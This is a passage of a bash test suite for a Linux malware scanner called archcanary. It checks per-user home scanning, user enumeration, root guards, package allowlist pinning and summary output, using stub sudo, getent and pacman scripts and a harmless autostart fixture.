    sed -n '/^_run_scan_all_homes()/,/^}/p' "$REPO_DIR/archcanary.sh"
    sed -n '/^_resolve_and_store_scan_users()/,/^}/p' "$REPO_DIR/archcanary.sh"
    sed -n '/^_sah_parse_checks()/,/^}/p' "$REPO_DIR/archcanary.sh"
    sed -n '/^_sah_status_to_code()/,/^}/p' "$REPO_DIR/archcanary.sh"
    sed -n '/^_is_behavior_check_name()/,/^}/p' "$REPO_DIR/archcanary.sh"
    sed -n '/^_print_summary_row()/,/^}/p' "$REPO_DIR/archcanary.sh"
    sed -n '/^_print_summary()/,/^}/p' "$REPO_DIR/archcanary.sh"
    sed -n '/^_is_sah_per_user_check()/,/^}/p' "$REPO_DIR/archcanary.sh"
    sed -n '/^_print_summary_general_only()/,/^}/p' "$REPO_DIR/archcanary.sh"
    sed -n '/^_print_sah_per_user_checks()/,/^}/p' "$REPO_DIR/archcanary.sh"
    sed -n '/^_print_sah_section_header()/,/^}/p' "$REPO_DIR/archcanary.sh"
    sed -n '/^_print_scan_summary_section()/,/^}/p' "$REPO_DIR/archcanary.sh"
    sed -n '/^_warn_scan_homes_flag_interactions()/,/^}/p' "$REPO_DIR/archcanary.sh"
}

test_enumerate_local_users() {
    local fns scratch fake_passwd
    fns=$(mktemp)
    _sah_extract_fns > "$fns"
    scratch=$(mktemp -d)
    mkdir -p "$scratch/alice" "$scratch/bob" "$scratch/carol"
    # nohome deliberately not created — the home-dir-exists filter must
    # exclude it.
    fake_passwd="$scratch/passwd"
    cat > "$fake_passwd" <<EOF
root:x:0:0::/root:/bin/bash
daemon:x:1:1::/usr/bin:/usr/bin/nologin
service:x:900:900::/var/lib/service:/usr/bin/nologin
alice:x:1000:1000::$scratch/alice:/bin/bash
bob:x:1001:1001::$scratch/bob:/bin/zsh
carol:x:1002:1002::$scratch/carol:/usr/bin/nologin
nohome:x:1003:1003::$scratch/nohome:/bin/bash
EOF

    local out
    out=$(bash -c "
        source '$fns'
        _SCAN_ALL_HOMES_TEST_PASSWD='$fake_passwd'
        _enumerate_local_users users
        printf '%s\n' \"\${users[@]}\"
    ")
    if [[ "$out" == *"alice:$scratch/alice"* && "$out" == *"bob:$scratch/bob"* && \
          "$out" != *"root:"* && "$out" != *"daemon:"* && "$out" != *"service:"* && \
          "$out" != *"carol:"* && "$out" != *"nohome:"* ]]; then
        pass "enumerate_local_users: UID range, nologin/false shell, and missing-home filters all apply"
    else
        fail "enumerate_local_users: unexpected user set, out: $out"
    fi

    local out2
    out2=$(bash -c "
        source '$fns'
        _SCAN_ALL_HOMES_TEST_PASSWD='$fake_passwd'
        SCAN_ALL_HOMES_EXCLUDE='bob'
        _enumerate_local_users users
        printf '%s\n' \"\${users[@]}\"
    ")
    if [[ "$out2" == *"alice:"* && "$out2" != *"bob:"* ]]; then
        pass "enumerate_local_users: SCAN_ALL_HOMES_EXCLUDE skips the named user"
    else
        fail "enumerate_local_users: exclude list not respected, out: $out2"
    fi

    rm -f "$fns"
    rm -rf "$scratch"
}

test_resolve_scan_user_opts() {
    local fns scratch fake_passwd
    fns=$(mktemp)
    _sah_extract_fns > "$fns"
    scratch=$(mktemp -d)
    mkdir -p "$scratch/alice" "$scratch/bob"
    # nohome deliberately not created -- a named user with no home dir must
    # be a hard error here (unlike enumeration, which just silently drops it).

    fake_passwd="$scratch/passwd"
    cat > "$fake_passwd" <<EOF
alice:x:1000:1000::$scratch/alice:/bin/bash
bob:x:1001:1001::$scratch/bob:/bin/zsh
nohome:x:1002:1002::$scratch/nohome:/bin/bash
EOF

    local out rc=0
    out=$(bash -c "
        source '$fns'
        _SCAN_ALL_HOMES_TEST_PASSWD='$fake_passwd'
        SCAN_USER_OPTS=(bob alice bob)
        _resolve_scan_user_opts users
        printf '%s\n' \"\${users[@]}\"
    " 2>&1) || rc=$?
    if [[ $rc -eq 0 && "$out" == "bob:$scratch/bob"$'\n'"alice:$scratch/alice" ]]; then
        pass "resolve_scan_user_opts: repeatable, order-preserving, de-duped"
    else
        fail "resolve_scan_user_opts: expected bob then alice, deduped, rc=$rc, out: $out"
    fi

    rc=0
    out=$(bash -c "
        source '$fns'
        _SCAN_ALL_HOMES_TEST_PASSWD='$fake_passwd'
        SCAN_USER_OPTS=(ghost)
        _resolve_scan_user_opts users
    " 2>&1) || rc=$?
    if [[ $rc -eq 1 && "$out" == *"'ghost' is not a known local user"* ]]; then
        pass "resolve_scan_user_opts: unknown username is a hard error"
    else
        fail "resolve_scan_user_opts: expected unknown-user error, rc=$rc, out: $out"
    fi

    rc=0
    out=$(bash -c "
        source '$fns'
        _SCAN_ALL_HOMES_TEST_PASSWD='$fake_passwd'
        SCAN_USER_OPTS=(nohome)
        _resolve_scan_user_opts users
    " 2>&1) || rc=$?
    if [[ $rc -eq 1 && "$out" == *"'nohome' has no home directory"* ]]; then
        pass "resolve_scan_user_opts: known user with no home dir is a hard error"
    else
        fail "resolve_scan_user_opts: expected no-home-dir error, rc=$rc, out: $out"
    fi

    # Regression: a failing `getent passwd NAME` (not just an ordinary "not
    # found") must not silently kill the whole script under set -e --
    # /code-review found the original bulk `getent passwd | awk ...` did
    # exactly that whenever getent itself failed (e.g. sssd's
    # `enumerate = false`, common on LDAP/AD-joined systems, refuses bulk
    # listing while still answering targeted lookups -- which is also why
    # the fix switched to a targeted `getent passwd NAME` call). Reproduced
    # directly: a fake `getent` that exits nonzero with no output, WITHOUT
    # the test-seam env var (so the real getent-calling branch runs), under
    # explicit `set -e` in the test shell itself -- the extracted function
    # snippet doesn't carry the real script's own `set -euo pipefail`.
    local fake_bin
    fake_bin=$(mktemp -d)
    cat > "$fake_bin/getent" <<'EOF'
#!/usr/bin/env bash
exit 2
EOF
    chmod +x "$fake_bin/getent"
    rc=0
    out=$(PATH="$fake_bin:$PATH" bash -c "
        set -euo pipefail
        source '$fns'
        SCAN_USER_OPTS=(alice)
        _resolve_scan_user_opts users
        echo 'UNREACHABLE ON FAILURE'
    " 2>&1) || rc=$?
    if [[ $rc -eq 1 && "$out" == *"'alice' is not a known local user"* && \
          "$out" != *UNREACHABLE* ]]; then
        pass "resolve_scan_user_opts: a failing getent reports the normal error instead of silently killing the script"
    else
        fail "resolve_scan_user_opts: expected clean error on getent failure (not a silent set -e death), rc=$rc, out: $out"
    fi
    rm -rf "$fake_bin"

    rm -f "$fns"
    rm -rf "$scratch"
}

# ---------------------------------------------------------------------------
# _resolve_and_store_scan_users (the early, pre-log-redirect validation step
# /code-review found missing -- previously a --scan-user typo wasn't caught
# until deep inside _run_scan_all_homes, after other requested checks had
# already run and, in --format=json mode, after the log-only redirect, so a
# JSON caller's actual stdout was completely empty on error). Must populate
# _SAH_RESOLVED_USERS for valid names, leave it empty (no error) when
# SCAN_USER_OPTS is empty (the --scan-all-homes / normal-scan case), and
# propagate _resolve_scan_user_opts's hard error for an invalid name.
# ---------------------------------------------------------------------------
test_resolve_and_store_scan_users() {
    local fns scratch fake_passwd
    fns=$(mktemp)
    _sah_extract_fns > "$fns"
    scratch=$(mktemp -d)
    mkdir -p "$scratch/alice" "$scratch/bob"
    fake_passwd="$scratch/passwd"
    cat > "$fake_passwd" <<EOF
alice:x:1000:1000::$scratch/alice:/bin/bash
bob:x:1001:1001::$scratch/bob:/bin/zsh
EOF

    local out rc=0
    out=$(bash -c "
        source '$fns'
        _SCAN_ALL_HOMES_TEST_PASSWD='$fake_passwd'
        SCAN_USER_OPTS=(alice bob)
        _resolve_and_store_scan_users
        printf '%s\n' \"\${_SAH_RESOLVED_USERS[@]}\"
    " 2>&1) || rc=$?
    if [[ $rc -eq 0 && "$out" == "alice:$scratch/alice"$'\n'"bob:$scratch/bob" ]]; then
        pass "resolve_and_store_scan_users: populates _SAH_RESOLVED_USERS for valid names"
    else
        fail "resolve_and_store_scan_users: expected alice+bob resolved, rc=$rc, out: $out"
    fi

    rc=0
    out=$(bash -c "
        source '$fns'
        _SCAN_ALL_HOMES_TEST_PASSWD='$fake_passwd'
        SCAN_USER_OPTS=()
        _resolve_and_store_scan_users
        echo \"count=\${#_SAH_RESOLVED_USERS[@]}\"
    " 2>&1) || rc=$?
    if [[ $rc -eq 0 && "$out" == "count=0" ]]; then
        pass "resolve_and_store_scan_users: no-op (empty, no error) when SCAN_USER_OPTS is empty"
    else
        fail "resolve_and_store_scan_users: expected a clean no-op with empty SCAN_USER_OPTS, rc=$rc, out: $out"
    fi

    rc=0
    out=$(bash -c "
        source '$fns'
        _SCAN_ALL_HOMES_TEST_PASSWD='$fake_passwd'
        SCAN_USER_OPTS=(ghost)
        _resolve_and_store_scan_users
    " 2>&1) || rc=$?
    if [[ $rc -eq 1 && "$out" == *"'ghost' is not a known local user"* ]]; then
        pass "resolve_and_store_scan_users: propagates the hard error for an unknown username"
    else
        fail "resolve_and_store_scan_users: expected unknown-user error, rc=$rc, out: $out"
    fi

    rm -f "$fns"
    rm -rf "$scratch"
}

# ---------------------------------------------------------------------------
# The "--- [10b] ... ---" section header must list the deduped names
# actually scanned (from _SAH_RESOLVED_USERS), not the raw, possibly
# repeated SCAN_USER_OPTS CLI array -- /code-review found
# --scan-user=bob --scan-user=alice --scan-user=bob printed "bob alice bob"
# even though only one child scan and one "Check summary: USER bob" table
# ever happen.
# ---------------------------------------------------------------------------
test_sah_section_header_deduped_names() {
    local fns
    fns=$(mktemp)
    _sah_extract_fns > "$fns"

    local out
    out=$(bash -c "
        source '$fns'
        SCAN_ALL_HOMES=false
        _SAH_RESOLVED_USERS=(bob:/home/bob alice:/home/alice)
        _print_sah_section_header
    ")
    if [[ "$out" == "--- [10b] Scan user home(s): bob alice (npm/bun/yarn/pnpm/pkgbuild/autostart) ---" ]]; then
        pass "sah_section_header: lists deduped names from _SAH_RESOLVED_USERS, not raw SCAN_USER_OPTS"
    else
        fail "sah_section_header: expected 'bob alice' (deduped), out: $out"
    fi

    out=$(bash -c "
        source '$fns'
        SCAN_ALL_HOMES=true
        _SAH_RESOLVED_USERS=()
        _print_sah_section_header
    ")
    if [[ "$out" == "--- [10b] Scan all local user homes (npm/bun/yarn/pnpm/pkgbuild/autostart) ---" ]]; then
        pass "sah_section_header: --scan-all-homes wording unaffected"
    else
        fail "sah_section_header: expected the scan-all-homes header, out: $out"
    fi

    rm -f "$fns"
}

test_scan_all_homes_worst_of_n() {
    local fns scratch fake_bin fake_passwd empty_list
    fns=$(mktemp)
    _sah_extract_fns > "$fns"
    scratch=$(mktemp -d)
    fake_bin="$scratch/bin"
    mkdir -p "$scratch/alice" "$scratch/bob/.config/autostart" "$scratch/carol" "$fake_bin"

    fake_passwd="$scratch/passwd"
    cat > "$fake_passwd" <<EOF
alice:x:1000:1000::$scratch/alice:/bin/bash
bob:x:1001:1001::$scratch/bob:/bin/bash
carol:x:1002:1002::$scratch/carol:/bin/bash
EOF

    cat > "$scratch/bob/.config/autostart/evil.desktop" <<EOF
[Desktop Entry]
Type=Application
Name=Suspicious
Exec=$scratch/does-not-exist-binary
EOF

    # Fake sudo: -H -u <user> -- <cmd...>. carol's invocation fails outright
    # (simulates a real sudo/auth failure) so the "no parseable output ->
    # WARNING, not silent CLEAN" path gets exercised too.
    cat > "$fake_bin/sudo" <<EOF
#!/usr/bin/env bash
shift; shift
user="\$1"; shift
shift
if [[ "\$user" == carol ]]; then
    exit 1
fi
home=\$(awk -F: -v u="\$user" '\$1==u{print \$6}' "$fake_passwd")
HOME="\$home" exec "\$@"
EOF
    chmod +x "$fake_bin/sudo"

    empty_list="$scratch/empty_list.txt"
    echo "nonexistent-malicious-pkg-xyz" > "$empty_list"

    local out
    out=$(PATH="$fake_bin:$PATH" bash -c "
        source '$fns'
        _SCAN_ALL_HOMES_TEST_PASSWD='$fake_passwd'
        _SCAN_ALL_HOMES_TEST_BIN='$REPO_DIR/archcanary.sh'
        EXIT_CODE=0
        _SUMMARY_NAMES=(); _SUMMARY_CODES=(); _SUMMARY_IDX=()
        _rec() { _SUMMARY_NAMES+=(\"\$1\"); _SUMMARY_CODES+=(\"\$2\"); _SUMMARY_IDX+=(\"\${3:-}\"); }
        MALICIOUS_NPM_LIST='$empty_list'
        PACKAGE_LIST_FILE='$empty_list'
        CHAOS_RAT_LIST='$empty_list'
        RUSSIAN_SPAM_LIST='$empty_list'
        COMMUNITY_REPORTS_LIST='$empty_list'
        _run_scan_all_homes
        for i in \"\${!_SUMMARY_NAMES[@]}\"; do
            echo \"\${_SUMMARY_NAMES[\$i]}=\${_SUMMARY_CODES[\$i]}\"
        done
        echo \"EXIT_CODE=\$EXIT_CODE\"
    " 2>&1)

    if [[ "$out" == *"Autostart, shell RCs, user bin=2"* ]]; then
        pass "scan_all_homes: worst-of-N reflects the flagged user's autostart finding"
    else
        fail "scan_all_homes: expected 'Autostart, shell RCs, user bin=2', out: $out"
    fi
    if [[ "$out" == *"npm cache=0"* ]]; then
        pass "scan_all_homes: an unrelated check stays clean when no user triggers it"
    else
        fail "scan_all_homes: expected 'npm cache=0', out: $out"
    fi
    if [[ "$out" == *"=== user: alice"* && "$out" == *"=== user: bob"* ]]; then
        pass "scan_all_homes: narrative log includes per-user sections"
    else
        fail "scan_all_homes: expected per-user narrative sections, out: $out"
    fi
    if [[ "$out" == *"WARNING: no log produced for carol"* || \
          "$out" == *"WARNING: could not evaluate result for carol"* ]]; then
        pass "scan_all_homes: a failed per-user subprocess is reported as WARNING, not silently CLEAN"
    else
        fail "scan_all_homes: expected a WARNING for carol's failed subprocess, out: $out"
    fi
    if [[ "$out" == *"EXIT_CODE=2"* ]]; then
        pass "scan_all_homes: EXIT_CODE reflects the worst finding across all users"
    else
        fail "scan_all_homes: expected EXIT_CODE=2, out: $out"
    fi

    rm -f "$fns"
    rm -rf "$scratch"
}

test_scan_all_homes_root_guard() {
    local out rc=0
    out=$("$REPO_DIR/archcanary.sh" --scan-all-homes 2>&1) || rc=$?
    if [[ $rc -eq 1 && "$out" == *"--scan-all-homes/--scan-user requires root"* ]]; then
        pass "scan_all_homes: non-root invocation rejected with a clear error"
    else
        fail "scan_all_homes: expected root-required rejection, rc=$rc, out: $out"
    fi

    # --doctor bypasses the guard (nothing root-requiring actually runs) and
    # instead reports the flag as ignored, matching --refresh/--full's
    # existing "ignored under --doctor" convention.
    rc=0
    out=$("$REPO_DIR/archcanary.sh" --doctor --scan-all-homes 2>&1) || rc=$?
    if [[ "$out" == *"following flags are ignored with --doctor"*"--scan-all-homes"* ]]; then
        pass "scan_all_homes: --doctor --scan-all-homes bypasses the root guard, reports as ignored"
    else
        fail "scan_all_homes: expected --doctor to bypass the guard and report ignored flag, rc=$rc, out: $out"
    fi
}

test_scan_all_homes_flag_wiring() {
    local out rc=0
    out=$("$REPO_DIR/archcanary.sh" --full \
        --package-list="$SCRIPT_DIR/fake_package_lists/simple.txt" \
        --malicious-npm-list="$SCRIPT_DIR/fake_npm_lists/malicious_npm.txt" \
        --no-notify --no-summary 2>&1) || rc=$?
    if [[ "$out" != *"--scan-all-homes requires root"* ]]; then
        pass "scan_all_homes: --full does not implicitly enable --scan-all-homes"
    else
        fail "scan_all_homes: --full incorrectly triggered the --scan-all-homes root guard, out: $out"
    fi
}

test_check_current_install_date_cutoff() {
    local d out
    d=$(mktemp -d)
    mkdir -p "$d/bin"
    printf 'oldpkg\nnewpkg\n' > "$d/list.txt"
    cat > "$d/bin/pacman" << 'FAKE'
#!/bin/sh
case "$*" in
 "-Qmq"*|"-Qq"*) printf 'oldpkg\nnewpkg\n';;
 "-Qi -- oldpkg") echo "Install Date    : Sun 01 Feb 2026 10:00:00 AM CET";;
 "-Qi -- newpkg") echo "Install Date    : Mon 10 Aug 2026 10:00:00 AM CEST";;
esac
FAKE
    chmod +x "$d/bin/pacman"
    out=$(PATH="$d/bin:$PATH" PACKAGE_LIST_FILE="$d/list.txt" timeout 60 "$REPO_DIR/archcanary.sh" 2>&1 | sed -n '/--- \[1\]/,/--- \[2\]/p') || true
    rm -rf "$d"
    if [[ "$out" == *"- oldpkg"*"before 2026-06-09"* && "$out" == *"1 possibly infected"* \
          && "$out" == *"- newpkg (installed"* && "$out" != *"allowlist-add=package:oldpkg"* ]]; then
        pass "check_current: install before campaign cutoff -> note; after -> still warned"
    else
        fail "check_current: install-date cutoff wrong, out: $out"
    fi
}

test_package_allowlist_pin() {
    local d out h
    d=$(mktemp -d)
    mkdir -p "$d/bin" "$d/db/pinpkg-1.0-1"
    printf 'pinpkg\n' > "$d/list.txt"
    printf 'mtree-v1' > "$d/db/pinpkg-1.0-1/mtree"
    h=$(sha256sum "$d/db/pinpkg-1.0-1/mtree"); h="${h%% *}"
    printf 'pinpkg sha256:%s 2026-11-04\n' "$h" > "$d/allow.conf"
    cat > "$d/bin/pacman" << 'FAKE'
#!/bin/sh
case "$*" in
 "-Qmq"*|"-Qq"*) echo pinpkg;;
 "-Q -- pinpkg") echo "pinpkg 1.0-1";;
 "-Qi -- pinpkg") echo "Install Date    : Mon 10 Aug 2026 10:00:00 AM CEST";;
esac
FAKE
    chmod +x "$d/bin/pacman"
    local run='PATH="$d/bin:$PATH" PACKAGE_LIST_FILE="$d/list.txt" PACKAGE_ALLOWLIST_FILE="$d/allow.conf" PACMAN_LOCAL_DB="$d/db" timeout 60 "$REPO_DIR/archcanary.sh" 2>&1 | sed -n "/--- \[1\]/,/--- \[2\]/p"'
    out=$(eval "$run") || true
    if [[ "$out" == *"allowlisted (verified clean): pinpkg"* && "$out" != *"changed since"* ]]; then
        pass "package pin: unchanged package stays allowlisted"
    else
        fail "package pin: unchanged package not allowlisted, out: $out"
    fi
    printf 'tampered' > "$d/db/pinpkg-1.0-1/mtree"
    out=$(eval "$run") || true
    if [[ "$out" == *"2026-11-04, package changed since"* && "$out" == *"allowlist-add=package:pinpkg"* ]]; then
        pass "package pin: changed package re-flagged with re-pin hint"
    else
        fail "package pin: changed package not flagged, out: $out"
    fi
    rm -rf "$d"
}

test_scan_user_cli_flags() {
    local out rc=0

    # Same root guard as --scan-all-homes, worded to cover both flags.
    out=$("$REPO_DIR/archcanary.sh" --scan-user=alice 2>&1) || rc=$?
    if [[ $rc -eq 1 && "$out" == *"--scan-all-homes/--scan-user requires root"* ]]; then
        pass "scan_user: non-root invocation rejected with a clear error"
    else
        fail "scan_user: expected root-required rejection, rc=$rc, out: $out"
    fi

    # --doctor bypasses the guard, same convention as --scan-all-homes.
    rc=0
    out=$("$REPO_DIR/archcanary.sh" --doctor --scan-user=alice 2>&1) || rc=$?
    if [[ "$out" == *"following flags are ignored with --doctor"*"--scan-user"* ]]; then
        pass "scan_user: --doctor --scan-user bypasses the root guard, reports as ignored"
    else
        fail "scan_user: expected --doctor to bypass the guard and report ignored flag, rc=$rc, out: $out"
    fi

    # Combining both is ambiguous (scan everyone vs. scan just these) --
    # rejected before the root guard even runs, so this is testable non-root.
    rc=0
    out=$("$REPO_DIR/archcanary.sh" --scan-all-homes --scan-user=alice 2>&1) || rc=$?
    if [[ $rc -eq 1 && "$out" == *"mutually exclusive"* ]]; then
        pass "scan_user: --scan-all-homes + --scan-user together rejected as mutually exclusive"
    else
        fail "scan_user: expected mutual-exclusion rejection, rc=$rc, out: $out"
    fi
}

# ---------------------------------------------------------------------------
# scan_all_homes must not leak the invoking (root/sudo) process's own list
# paths into other users' child scans. Regression coverage for a real bug:
# `sudo archcanary --scan-all-homes`'s $MALICIOUS_NPM_LIST/$PACKAGE_LIST_FILE/
# etc. resolve to the SUDO_USER's own $HOME/.config/archcanary (via the
# HOME-rebind earlier in the script) -- fine for that user's own child scan,
# but a second real account (e.g. a freshly-created `leonie`) has no access
# into the first user's home. Passing those paths through via
# --malicious-npm-list=/--package-list=/etc made the file look "missing" to
# every other user, and the self-heal bundled-default `cp` then also failed
# (no write access into someone else's home), producing an unparseable
# WARNING for every user but the invoking one. Fix: don't pass those flags at
# all -- each child resolves its own list paths from its own $HOME, same as
# a standalone run or archcanary-user.service.
# ---------------------------------------------------------------------------
test_scan_all_homes_no_cross_user_list_paths() {
    local fns scratch fake_bin fake_passwd argv_log
    fns=$(mktemp)
    _sah_extract_fns > "$fns"
    scratch=$(mktemp -d)
    fake_bin="$scratch/bin"
    mkdir -p "$scratch/alice" "$scratch/bob" "$fake_bin"

    fake_passwd="$scratch/passwd"
    cat > "$fake_passwd" <<EOF
alice:x:1000:1000::$scratch/alice:/bin/bash
bob:x:1001:1001::$scratch/bob:/bin/bash
EOF

    argv_log="$scratch/argv.log"
    # Fake sudo: -H -u <user> -- <cmd...>. Logs the full argv it was asked to
    # run instead of execing anything -- this test only cares what
    # _run_scan_all_homes decided to pass, not a child's actual scan result.
    cat > "$fake_bin/sudo" <<EOF
#!/usr/bin/env bash
shift; shift
user="\$1"; shift
shift
{ printf 'user=%s' "\$user"; printf ' %q' "\$@"; printf '\n'; } >> "$argv_log"
echo '{}'
EOF
    chmod +x "$fake_bin/sudo"

    # Realistic invoking-process state: paths rebound into one real user's
    # home, exactly like $MALICIOUS_NPM_LIST etc. after the SUDO_USER
    # HOME-rebind in the real report.
    PATH="$fake_bin:$PATH" bash -c "
        source '$fns'
        _SCAN_ALL_HOMES_TEST_PASSWD='$fake_passwd'
        _SCAN_ALL_HOMES_TEST_BIN='/usr/bin/true'
        EXIT_CODE=0
        _rec() { :; }
        MALICIOUS_NPM_LIST='/home/vogel/.config/archcanary/malicious_npm_packages.txt'
        PACKAGE_LIST_FILE='/home/vogel/.config/archcanary/package_list.txt'
        CHAOS_RAT_LIST='/home/vogel/.config/archcanary/chaos_rat_packages.txt'
        RUSSIAN_SPAM_LIST='/home/vogel/.config/archcanary/malicious_russian_spam_packages.txt'
        COMMUNITY_REPORTS_LIST='/home/vogel/.config/archcanary/community_reports.txt'
        _run_scan_all_homes
    " >/dev/null 2>&1

    local argv
    argv=$(cat "$argv_log" 2>/dev/null)
    if [[ "$argv" == *"user=alice"* && "$argv" == *"user=bob"* && \
          "$argv" != *"--malicious-npm-list"* && "$argv" != *"--package-list"* && \
          "$argv" != *"--chaos-rat-list"* && "$argv" != *"--russian-spam-list"* && \
          "$argv" != *"--community-list"* ]]; then
        pass "scan_all_homes: per-user child invocations don't leak the invoking user's list paths"
    else
        fail "scan_all_homes: expected no --*-list flags in child invocations, argv: $argv"
    fi

    rm -f "$fns"
    rm -rf "$scratch"
}

# ---------------------------------------------------------------------------
# _run_scan_all_homes must scan exactly the users named via SCAN_USER_OPTS,
# not fall back to enumerating everyone -- the whole point of --scan-user
# over --scan-all-homes is scoping down to specific accounts.
# ---------------------------------------------------------------------------
test_scan_user_targets_named_users_only() {
    local fns scratch fake_bin fake_passwd argv_log
    fns=$(mktemp)
    _sah_extract_fns > "$fns"
    scratch=$(mktemp -d)
    fake_bin="$scratch/bin"
    mkdir -p "$scratch/alice" "$scratch/bob" "$scratch/carol" "$fake_bin"

    fake_passwd="$scratch/passwd"
    cat > "$fake_passwd" <<EOF
alice:x:1000:1000::$scratch/alice:/bin/bash
bob:x:1001:1001::$scratch/bob:/bin/bash
carol:x:1002:1002::$scratch/carol:/bin/bash
EOF

    argv_log="$scratch/argv.log"
    cat > "$fake_bin/sudo" <<EOF
#!/usr/bin/env bash
shift; shift
user="\$1"; shift
shift
printf 'user=%s\n' "\$user" >> "$argv_log"
echo '{}'
EOF
    chmod +x "$fake_bin/sudo"

    PATH="$fake_bin:$PATH" bash -c "
        source '$fns'
        _SCAN_ALL_HOMES_TEST_PASSWD='$fake_passwd'
        _SCAN_ALL_HOMES_TEST_BIN='/usr/bin/true'
        EXIT_CODE=0
        _rec() { :; }
        SCAN_USER_OPTS=(carol alice carol)
        _resolve_and_store_scan_users
        _run_scan_all_homes
    " >/dev/null 2>&1

    local argv
    argv=$(cat "$argv_log" 2>/dev/null)
    local carol_count
    carol_count=$(grep -c '^user=carol$' "$argv_log" 2>/dev/null || true)
    if [[ "$argv" == *"user=carol"* && "$argv" == *"user=alice"* && \
          "$argv" != *"user=bob"* && "$carol_count" -eq 1 ]]; then
        pass "scan_user: only the named users are scanned, repeats collapsed to one invocation each"
    else
        fail "scan_user: expected exactly carol+alice (deduped, no bob), argv: $argv"
    fi

    rm -f "$fns"
    rm -rf "$scratch"
}

# ---------------------------------------------------------------------------
# _run_scan_all_homes must capture each user's own PER-CHECK results (not
# just a coarse overall verdict) into _SAH_USER_NAMES/_SAH_USER_CHECKS, and
# _print_sah_per_user_checks must render one full check-by-check table per
# user -- clean/warning render plainly, a code-2 behavior-based check
# (PKGBUILD obfuscation scan) renders as REVIEW while a code-2 non-behavior
# one (npm cache) renders as INFECTED (same _is_behavior_check_name
# distinction _print_summary uses), and a child that produced no parseable
# output at all (the existing "could not evaluate" narrative path) gets a
# one-line fallback instead of a table of blanks.
# ---------------------------------------------------------------------------
test_scan_user_per_user_checks() {
    local fns scratch fake_bin fake_passwd
    fns=$(mktemp)
    _sah_extract_fns > "$fns"
    scratch=$(mktemp -d)
    fake_bin="$scratch/bin"
    mkdir -p "$scratch/alice" "$scratch/bob" "$scratch/carol" "$scratch/dave" "$fake_bin"

    fake_passwd="$scratch/passwd"
    cat > "$fake_passwd" <<EOF
alice:x:1000:1000::$scratch/alice:/bin/bash
bob:x:1001:1001::$scratch/bob:/bin/bash
carol:x:1002:1002::$scratch/carol:/bin/bash
dave:x:1003:1003::$scratch/dave:/bin/bash
EOF

    # Fake sudo hands back canned per-check JSON instead of running a real
    # scan. carol's invocation fails outright (exit 1, no output) to
    # exercise the "could not evaluate" fallback.
    cat > "$fake_bin/sudo" <<'EOF'
#!/usr/bin/env bash
shift; shift
user="$1"; shift
shift
clean6='[{"name":"npm cache","status":"clean"},{"name":"bun cache","status":"clean"},{"name":"yarn cache","status":"clean"},{"name":"pnpm cache","status":"clean"},{"name":"PKGBUILD obfuscation scan","status":"clean"},{"name":"Autostart, shell RCs, user bin","status":"clean"}]'
case "$user" in
    alice) echo "{\"result\":\"clean\",\"checks\":$clean6}" ;;
    bob)   echo '{"result":"warnings","checks":[{"name":"npm cache","status":"clean"},{"name":"bun cache","status":"clean"},{"name":"yarn cache","status":"clean"},{"name":"pnpm cache","status":"clean"},{"name":"PKGBUILD obfuscation scan","status":"clean"},{"name":"Autostart, shell RCs, user bin","status":"warning"}]}' ;;
    carol) exit 1 ;;
    dave)  echo '{"result":"infected","checks":[{"name":"npm cache","status":"infected"},{"name":"bun cache","status":"clean"},{"name":"yarn cache","status":"clean"},{"name":"pnpm cache","status":"clean"},{"name":"PKGBUILD obfuscation scan","status":"infected"},{"name":"Autostart, shell RCs, user bin","status":"clean"}]}' ;;
esac
EOF
    chmod +x "$fake_bin/sudo"

    local out
    out=$(PATH="$fake_bin:$PATH" bash -c "
        source '$fns'
        _SCAN_ALL_HOMES_TEST_PASSWD='$fake_passwd'
        _SCAN_ALL_HOMES_TEST_BIN='/usr/bin/true'
        EXIT_CODE=0
        _rec() { :; }
        SCAN_USER_OPTS=(alice bob carol dave)
        _resolve_and_store_scan_users
        _run_scan_all_homes >/dev/null
        _SEP55='-----'
        _SYM_CLEAN='CLEAN_ICON'
        _SYM_WARNINGS='WARN_ICON'
        _SYM_REVIEW_TXT='REVIEW_ICON'
        _SYM_INFECTED_TXT='INFECTED_ICON'
        _print_sah_per_user_checks
    " 2>&1)

    if [[ "$out" == *"Check summary: USER alice"* && "$out" == *"Check summary: USER bob"* && \
          "$out" == *"Check summary: USER carol"* && "$out" == *"Check summary: USER dave"* && \
          "$out" =~ 'Autostart, shell RCs, user bin'[[:space:]]+WARN_ICON && \
          "$out" == *"carol"*"(could not evaluate"* && \
          "$out" =~ 'npm cache'[[:space:]]+INFECTED_ICON && \
          "$out" =~ 'PKGBUILD obfuscation scan'[[:space:]]+REVIEW_ICON ]]; then
        pass "scan_user: per-user check tables render per-check detail, correct REVIEW/INFECTED split, and could-not-evaluate fallback"
    else
        fail "scan_user: expected 4 per-user tables with correct icons/fallback, out: $out"
    fi

    rm -f "$fns"
    rm -rf "$scratch"
}

# ---------------------------------------------------------------------------
# Regression coverage for a real report: `--scan-user=a --check-ldso
# --scan-user=b --check-ldso` made check_ldso's own result vanish from the
# final output entirely -- _print_sah_per_user_checks only ever covers the
# six per-user checks, so a general/machine-wide check (ld.so.preload,
# systemd, kmod, ...) recorded via the normal _rec path had nowhere left to
# render once _print_summary itself stopped being called for --scan-user.
# _print_summary_general_only must still show it, in its own "Check summary"
# table above the per-user ones -- and must print nothing at all when there
# is no such general check (bare --scan-user, the common case).
# ---------------------------------------------------------------------------
test_scan_user_general_check_still_shown() {
    local fns scratch fake_bin fake_passwd
    fns=$(mktemp)
    _sah_extract_fns > "$fns"
    scratch=$(mktemp -d)
    fake_bin="$scratch/bin"
    mkdir -p "$scratch/alice" "$fake_bin"

    fake_passwd="$scratch/passwd"
    cat > "$fake_passwd" <<EOF
alice:x:1000:1000::$scratch/alice:/bin/bash
EOF

    cat > "$fake_bin/sudo" <<'EOF'
#!/usr/bin/env bash
shift; shift; shift; shift
echo '{"result":"clean","checks":[{"name":"npm cache","status":"clean"},{"name":"bun cache","status":"clean"},{"name":"yarn cache","status":"clean"},{"name":"pnpm cache","status":"clean"},{"name":"PKGBUILD obfuscation scan","status":"clean"},{"name":"Autostart, shell RCs, user bin","status":"clean"}]}'
EOF
    chmod +x "$fake_bin/sudo"

    local out
    out=$(PATH="$fake_bin:$PATH" bash -c "
        source '$fns'
        _SCAN_ALL_HOMES_TEST_PASSWD='$fake_passwd'
        _SCAN_ALL_HOMES_TEST_BIN='/usr/bin/true'
        EXIT_CODE=0
        _SUMMARY_NAMES=(); _SUMMARY_CODES=(); _SUMMARY_IDX=()
        _rec() { _SUMMARY_NAMES+=(\"\$1\"); _SUMMARY_CODES+=(\"\$2\"); _SUMMARY_IDX+=(\"\${3:-}\"); }
        _SEP55='-----'
        _SYM_CLEAN='CLEAN_ICON'
